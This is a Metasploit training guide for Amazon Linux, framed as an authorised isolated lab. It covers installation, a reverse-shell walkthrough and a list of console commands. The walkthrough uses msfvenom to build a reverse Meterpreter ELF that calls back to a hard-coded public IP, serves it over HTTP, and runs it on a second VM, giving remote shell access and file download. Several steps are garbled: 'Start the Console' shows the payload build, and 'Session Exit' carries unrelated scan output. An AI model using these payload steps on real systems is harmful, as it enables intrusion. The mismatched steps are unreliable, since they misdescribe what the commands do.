# Metasploit Framework — Installation + Basic Commands
### Amazon Linux (2023 / 2) Practical Training Guide
 
> **Scope & Authorization Notice**
> This lab is for **authorized, isolated training environments only**. Only run Metasploit modules against your own lab VMs. Do not scan or target any system you do not own or have explicit written permission to test.
 
---
 
# 1. Metasploit Installation (Amazon Linux)
 
```bash
#!/usr/bin/env bash
#
# setup_metasploit.sh
# Installs Metasploit Framework + dependencies on Amazon Linux (2023 / 2)
# Run as root: sudo bash setup_metasploit.sh
#
# Design notes:
# - Does NOT use 'set -e' globally, since some steps (service enable/start,
#   package name detection) are expected to fail on one path and succeed
#   on a fallback path. Critical steps check their own exit codes instead.
# - Uses --allowerasing on all yum installs to avoid conflicts like
#   gnupg2 vs gnupg2-minimal on Amazon Linux 2023.
# - Package lists are bash arrays (not backslash-continued lines) so the
#   script survives copy/paste between editors without breaking on stray
#   carriage returns.
 
set -uo pipefail
 
echo "=== [1/7] Updating system ==="
yum update -y --allowerasing
if [ $? -ne 0 ]; then
    echo "WARNING: yum update reported errors, continuing anyway..."
fi
 
echo "=== [2/7] Installing base dependencies ==="
yum groupinstall -y "Development Tools" --allowerasing
 
BASE_DEPS=(
    curl
    git
    wget
    tar
    libpcap-devel
    openssl-devel
    readline-devel
    zlib-devel
    sqlite-devel
    ncurses-devel
    which
)
 
yum install -y --allowerasing "${BASE_DEPS[@]}"
if [ $? -ne 0 ]; then
    echo "ERROR: Failed to install base dependencies. Aborting."
    exit 1
fi
 
echo "=== [3/7] Installing PostgreSQL (Metasploit database) ==="
PG_PKG=""
if yum list postgresql15-server &>/dev/null; then
    PG_PKG="postgresql15"
elif yum list postgresql16-server &>/dev/null; then
    PG_PKG="postgresql16"
elif yum list postgresql-server &>/dev/null; then
    PG_PKG="postgresql"
else
    echo "ERROR: No postgresql-server package found in repos. Aborting."
    exit 1
fi
echo "Using PostgreSQL package: ${PG_PKG}"
 
yum install -y --allowerasing "${PG_PKG}" "${PG_PKG}-server" "${PG_PKG}-devel"
if [ $? -ne 0 ]; then
    echo "ERROR: Failed to install PostgreSQL. Aborting."
    exit 1
fi
 
echo "=== [4/7] Initializing PostgreSQL database ==="
PG_DATA_EXISTS=0
if [ -d /var/lib/pgsql/data ]; then
    PG_DATA_EXISTS=1
else
    for d in /var/lib/pgsql/*/data; do
        if [ -d "$d" ]; then
            PG_DATA_EXISTS=1
            break
        fi
    done
fi
 
if [ "$PG_DATA_EXISTS" -eq 1 ]; then
    echo "PostgreSQL data directory already exists, skipping initdb."
else
    postgresql-setup --initdb 2>/dev/null \
        || /usr/pgsql-15/bin/postgresql-15-setup initdb 2>/dev/null \
        || /usr/pgsql-16/bin/postgresql-16-setup initdb 2>/dev/null \
        || echo "NOTE: initdb may have already been run, or ran under a different service name."
fi
 
systemctl enable postgresql 2>/dev/null \
    || systemctl enable postgresql-15 2>/dev/null \
    || systemctl enable postgresql-16 2>/dev/null \
    || echo "NOTE: could not enable postgresql service automatically."
 
systemctl start postgresql 2>/dev/null \
    || systemctl start postgresql-15 2>/dev/null \
    || systemctl start postgresql-16 2>/dev/null \
    || echo "NOTE: could not start postgresql service automatically."
 
echo "=== [5/7] Installing Metasploit Framework (official installer) ==="
curl -sSf https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb -o /tmp/msfinstall
if [ $? -ne 0 ]; then
    echo "ERROR: Failed to download msfinstall script. Check network/internet access."
    exit 1
fi
chmod 755 /tmp/msfinstall
/tmp/msfinstall
if [ $? -ne 0 ]; then
    echo "ERROR: Metasploit installer failed. Check output above for details."
    exit 1
fi
 
echo "=== [6/7] Initializing Metasploit database ==="
msfdb init
if [ $? -ne 0 ]; then
    echo "WARNING: msfdb init reported an issue. Run 'msfdb status' manually after this script finishes."
fi
 
echo "=== [7/7] Verifying installation ==="
if command -v msfconsole &>/dev/null; then
    msfconsole -v
    echo ""
    echo "=================================================="
    echo " SUCCESS: Metasploit installation complete."
    echo " Run 'msfconsole' to start, then 'db_status' to"
    echo " confirm the database connection is active."
    echo "=================================================="
else
    echo ""
    echo "=================================================="
    echo " ERROR: msfconsole not found after installation."
    echo " Check the output above for failures."
    echo "=================================================="
    exit 1
fi
```
 
**Purpose:**
- Update Amazon Linux and install build dependencies.
- Install and initialize PostgreSQL (Metasploit's database backend).
- Install Metasploit Framework via Rapid7's official installer.
- Initialize the Metasploit database and verify the install.
 
**Expected Output (end of script):**
```
==================================================
 SUCCESS: Metasploit installation complete.
 Run 'msfconsole' to start, then 'db_status' to
 confirm the database connection is active.
==================================================
```
 
---
 
# 2. Basic Metasploit Commands
 
### 1. Start the Console
**Command**
```bash
msfvenom -p linux/x64/meterpreter_reverse_tcp \
LHOST=13.235.252.186 \
LPORT=1122 \
-f elf \
-o devil.elf
```
 
---
 
### 2. Start Temporary HTTP Server on VM1
**Command**
```
python3 -m http.server 8080

```
 
---
 
### 3. Download Payload on vm2 
**Command**
```
wget http://<VM1-PRIVATE-IP>:8080/devil.elf
chmod 777 devil.elf
```
---
 
### 4. Start Metasploit (VM1)
**Command**
```
sudo msfconsole

use exploit/multi/handler
set payload linux/x64/meterpreter_reverse_tcp
show options

set LHOST <VM1-PRIVATE-IP>
set LPORT 1122

show options
run
```

 
---
 
### 5. Run Payload on Target (VM2)
**Command**
```
./devil.elf
```
 
---
 
### 6. Meterpreter Session Enumeration
**Command**
```
sysinfo
getuid
ifconfig
ps
pwd
ls
```
 
---
 
### 7. File Transfer Practice
On VM2, create a harmless test file:
**Command**
```
echo "test file for lab" > /home/ec2-user/testfile.txt
```
**Then, in the Meterpreter session:**
```
download /home/ec2-user/testfile.txt
```
 
---
 
### 8. Linux Shell Practice
**Command**
```
shell
```
```
whoami
hostname
ifconfig
uname -a
exit
```
 
---
 
### 9. Session Exit
**Command**
```
exit
```
**Purpose:** Execute the currently configured module.
**Expected Output (simulated):**
```
[*] 172.31.x.x:           - 172.31.x.x:3000 - TCP OPEN
[*] Auxiliary module execution completed
```
 
---
 
### 10. Go Back (Exit Module Context)
**Command**
```
back
```
**Purpose:** Return to the main `msf6 >` prompt without closing the console.
**Expected Output:**
```
msf6 >
```
 
---
 
### 11. Exit the Console
**Command**
```
exit
```
**Purpose:** Close Metasploit Framework.
**Expected Output:**
```
[*] Shutting down...
```
 
---
 
# 3. Module Management Commands
 
### 12. Show All Exploit Modules
**Command**
```
show exploits
```
**Purpose:** List every exploit module available in the framework.
 
---
 
### 13. Show All Auxiliary Modules
**Command**
```
show auxiliary
```
**Purpose:** List every auxiliary module (scanners, fuzzers, admin tools, etc.).
 
---
 
### 14. Show All Post-Exploitation Modules
**Command**
```
show post
```
**Purpose:** List modules used after a session is already established.
 
---
 
### 15. Show Encoders and NOPs
**Command**
```
show encoders
show nops
```
**Purpose:** List available payload encoders and NOP generators.
 
---
 
### 16. Show Advanced Options
**Command**
```
show advanced
```
**Purpose:** Display advanced (usually hidden) options for the currently loaded module.
 
---
 
### 17. Set Global vs Single Options
**Command**
```
setg RHOSTS <VM1-Private-IP>
unsetg RHOSTS
unset RHOSTS
```
**Purpose:** `setg` applies an option across every module for the session; `unsetg` removes a global option; `unset` clears it from the current module only.
 
---
 
### 18. Check if a Target Is Vulnerable
**Command**
```
check
```
**Purpose:** For modules that support it, test whether the target looks vulnerable without running anything further.
**Expected Output (simulated):**
```
[*] 172.31.x.x:3000 - The target is not exploitable.
```
 
---
 
# 4. Database Commands
 
### 19. Create / Switch Workspace
**Command**
```
workspace -a lab-workspace
workspace lab-workspace
```
**Purpose:** Keep this lab's scan results separate from any other project's data.
 
---
 
### 20. Run Nmap from Inside Metasploit
**Command**
```
db_nmap -sV <VM1-Private-IP>
```
**Purpose:** Run an Nmap scan and automatically save the results into Metasploit's database.
 
---
 
### 21. List Discovered Hosts / Services / Vulns
**Command**
```
hosts
services
vulns
```
**Purpose:** Show hosts, open services, and any recorded vulnerabilities saved in the current workspace.
 
---
 
# 5. Session & Job Management
 
### 22. List Active Sessions
**Command**
```
sessions
```
**Purpose:** Show any open sessions from successfully run modules.
 
---
 
### 23. List and Manage Running Jobs
**Command**
```
jobs
jobs -K
```
**Purpose:** `jobs` lists modules currently running in the background; `jobs -K` stops all of them.
 
---
 
# 6. Console Utilities
 
### 24. Banner, Version, History
**Command**
```
banner
version
history
```
**Purpose:** `banner` redisplays the startup banner, `version` shows the Framework/console version, `history` lists commands typed in this session.
 
---
 
### 25. Run a Resource Script
**Command**
```
resource my_scan.rc
```
**Purpose:** Replay a saved list of console commands from a file — useful for repeating the same lab steps automatically.
 
---
 
## Lab Isolation & Ethics Checklist
 
- [ ] Metasploit is run **only** against your own lab VMs.
- [ ] No scanning or module execution against systems outside the authorized training environment.
- [ ] VM is kept in a private subnet / security group during the lab.
 
---
 
### End of Lab Document
 
